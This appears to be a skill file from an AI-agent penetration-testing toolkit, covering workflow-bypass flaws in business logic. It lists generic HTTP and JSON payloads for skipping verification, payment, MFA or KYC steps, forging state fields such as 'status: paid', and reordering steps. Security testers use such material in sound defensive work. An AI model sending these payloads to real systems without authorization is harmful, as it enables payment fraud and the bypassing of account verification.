---
skill: workflow-bypass
name: Workflow Bypass (Consolidator)
version: 1.0.0
category: logic
severity: high
owasp: [A04:2021]
cwe: [CWE-841]
tags: [vapt, logic, workflow, consolidator]
mcp_tools: [send_http1_request, get_proxy_history]
inputs: [target, endpoints, workflows]
outputs: [findings.json, evidence/]
---
# Workflow Bypass (Consolidator)

## Purpose
Consolidator — **load `99` first** (Phase 2 — Workflow manipulation).

## Cross-refs
- **`99-business-logic-vulnerabilities`** — **primary**
- `32-authentication-logic-flaws` — auth workflow (step skip)
- `98-race-conditions` — step-skip race
- `155-otp-validation-logic-flaws` · `156-email-verification-bypass`

## Top payloads (subset of 99)
```
# Step skipping
POST /complete-onboarding                    (skip email verify)
POST /verify-email {"token": "FAKE"}         (skip verification)
POST /create-account {"skip_verify": true}
POST /checkout {"skip_payment": true}
POST /premium/access {"skip_payment": true}

# State manipulation
{"stage": "verified"}
{"step": 3}
{"status": "paid"}
{"verified": true}
{"mfa_verified": true}
{"kyc_verified": true}
{"email_verified": true}

# Step reordering
POST /step2                                  (before step 1)
POST /step1, then POST /step1 again, then POST /step3
```

**Attack vectors**
- Skip verification (email / phone / KYC / MFA / captcha / terms).
- Skip payment.
- Skip approval step.
- Reorder steps.
- Reuse step token across steps.
- State field manipulation.
- Resubmit completed step.

## Confirmed when
- Step skipped → resource accessed
- State field manipulated → next step accepted
- Approval step bypassed

## Card
```markdown
---
skill: workflow-bypass
card: true
full: full/148-workflow-bypass.md
severity: high
---
# Workflow Bypass — Card

## Purpose
Skip / reorder workflow steps. Cross-ref `99`.

## Load when
- Multi-step flow (register → verify → onboard)
- Checkout → payment → confirm
- Approval workflow

## Top payloads
| Attack | Payload |
|---|---|
| Skip verify | `POST /complete-onboarding` |
| Fake token | `{"token": "FAKE"}` |
| State manip | `{"status": "paid"}` |
| Skip flag | `{"skip_verify": true}` |
| Reorder | `POST /step2` before step 1 |

## Confirmed when
- Step skipped → resource accessed
- State manipulated → flow bypassed

## Cross-refs
- **99 business logic** (primary)
- 32 auth logic · 98 race
- 155 OTP · 156 email verification
```